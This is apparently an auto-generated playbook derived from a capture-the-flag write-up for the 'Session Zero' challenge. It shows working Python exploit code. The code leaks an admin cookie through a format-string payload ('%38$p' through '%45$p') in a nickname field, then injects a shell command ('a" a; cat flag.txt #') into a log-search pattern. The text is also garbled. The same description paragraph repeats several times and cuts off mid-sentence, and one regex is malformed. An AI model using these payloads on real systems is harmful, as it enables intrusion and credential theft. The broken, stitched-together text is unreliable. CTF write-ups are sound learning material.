# Session Zero

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F7594875C306BEF5`
> Repository: ZeroDay-AGH/cyber-kampus-ctf-25-writeups
> Original path: session_zero/README.md
> Source: https://github.com/ZeroDay-AGH/cyber-kampus-ctf-25-writeups/blob/a16b35c70c9fa1661f2997019b57770b3cbf17f8/session_zero/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Unknown
**Difficulty:** 

## Description

The first vulnerability is in the function handle_home(). It uses snprintf to dynamically build a list of registered users. The admin cookie is also used in this function, and is copied onto the stack. This means we can leak it easily using %p or a similar format specifier. You can find the correct offsets by debugging or brute‑forcing. These offsets depend on the stack layout of the handle_home() function, and the format string allows us to inspect the stack until we locate where admin_cookie is stored. In this case, the admin cookie appears at offsets 38–45. We can register a user with a nickname containing these format specifiers. After registering the user and getting the list of active

## Concept

The first vulnerability is in the function handle_home(). It uses snprintf to dynamically build a list of registered users. The admin cookie is also used in this function, and is copied onto the stack. This means we can leak it easily using %p or a similar format specifier. You can find the correct offsets by debugging or brute‑forcing. These offsets depend on the stack layout of the handle_home() function, and the format string allows us to inspect the stack until we locate where admin_cookie is stored. In this case, the admin cookie appears at offsets 38–45. We can register a user with a nickname containing these format specifiers. After registering the user and getting the list of active

## Objective

Reproduce the documented solution for Session Zero and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Leaking admin cookie
- Leaking admin cookie (command 2)
- Leaking admin cookie (command 3)
- Admin panel

## Tools

file

## Phases

### analysis: Leaking admin cookie

The first vulnerability is in the function handle_home(). It uses snprintf to dynamically build a list of registered users. The admin cookie is also used in this function, and is copied onto the stack. This means we can leak it easily using %p or a similar format specifier. You can find the correct offsets by debugging or brute‑forcing. These offsets depend on the stack layout of the handle_home() function, and the format string allows us to inspect the stack until we locate where admin_cookie i

```c
snprintf(formatted, sizeof(formatted), g_users[i].nickname);
```

### analysis: Leaking admin cookie (command 2)

The first vulnerability is in the function handle_home(). It uses snprintf to dynamically build a list of registered users. The admin cookie is also used in this function, and is copied onto the stack. This means we can leak it easily using %p or a similar format specifier. You can find the correct offsets by debugging or brute‑forcing. These offsets depend on the stack layout of the handle_home() function, and the format string allows us to inspect the stack until we locate where admin_cookie i

```c
char admin_cookie[COOKIE_SIZE];
strcpy(admin_cookie, g_users[0].cookie);

if (strcmp(user->cookie, admin_cookie) == 0) {
    ...
```

### analysis: Leaking admin cookie (command 3)

The first vulnerability is in the function handle_home(). It uses snprintf to dynamically build a list of registered users. The admin cookie is also used in this function, and is copied onto the stack. This means we can leak it easily using %p or a similar format specifier. You can find the correct offsets by debugging or brute‑forcing. These offsets depend on the stack layout of the handle_home() function, and the format string allows us to inspect the stack until we locate where admin_cookie i

```py
nick = b'%38$p %39$p %40$p %41$p %42$p %43$p %44$p %45$p'
r = requests.post(HOST+'/register', {'nickname': nick})
session = r.cookies['session']

r = requests.get(HOST+'/', cookies={'session': session})
cookie_bytes = re.search(r'admin([^', r.text).group(1)

admin_cookie = b''.join(map(p64, map(lambda x: int(x, 16), cookie_bytes.split(' '))))[:-1].decode()
print(f'{admin_cookie = }')
```

### analysis: Admin panel

After getting the admin cookie, we can access the admin panel (/admin). The second vulnerability is in the log-searching functionality. The program dynamically builds a command that is passed to popen(). There is an OS command injection vulnerability here, because the command is built from user input without any validation. A user can close the quotation mark and execute any shell command (such as cat flag.txt).

```c
snprintf(cmd, sizeof(cmd), "grep -R \"%s\" %s 2>/dev/null", pattern, LOG_FILE);
FILE *fp = popen(cmd, "r");
```

### analysis: Admin panel (command 2)

After getting the admin cookie, we can access the admin panel (/admin). The second vulnerability is in the log-searching functionality. The program dynamically builds a command that is passed to popen(). There is an OS command injection vulnerability here, because the command is built from user input without any validation. A user can close the quotation mark and execute any shell command (such as cat flag.txt).

```py
r = requests.post(HOST+'/admin', cookies={'session': admin_cookie}, data={
    'pattern': 'a" a; cat flag.txt #'
})
print(r.text)
```

### analysis: Admin panel (command 3)

After getting the admin cookie, we can access the admin panel (/admin). The second vulnerability is in the log-searching functionality. The program dynamically builds a command that is passed to popen(). There is an OS command injection vulnerability here, because the command is built from user input without any validation. A user can close the quotation mark and execute any shell command (such as cat flag.txt).

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `ZeroDay-AGH/cyber-kampus-ctf-25-writeups`
- Path: `session_zero/README.md`
- Commit: `a16b35c70c9fa1661f2997019b57770b3cbf17f8`
- URL: https://github.com/ZeroDay-AGH/cyber-kampus-ctf-25-writeups/blob/a16b35c70c9fa1661f2997019b57770b3cbf17f8/session_zero/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
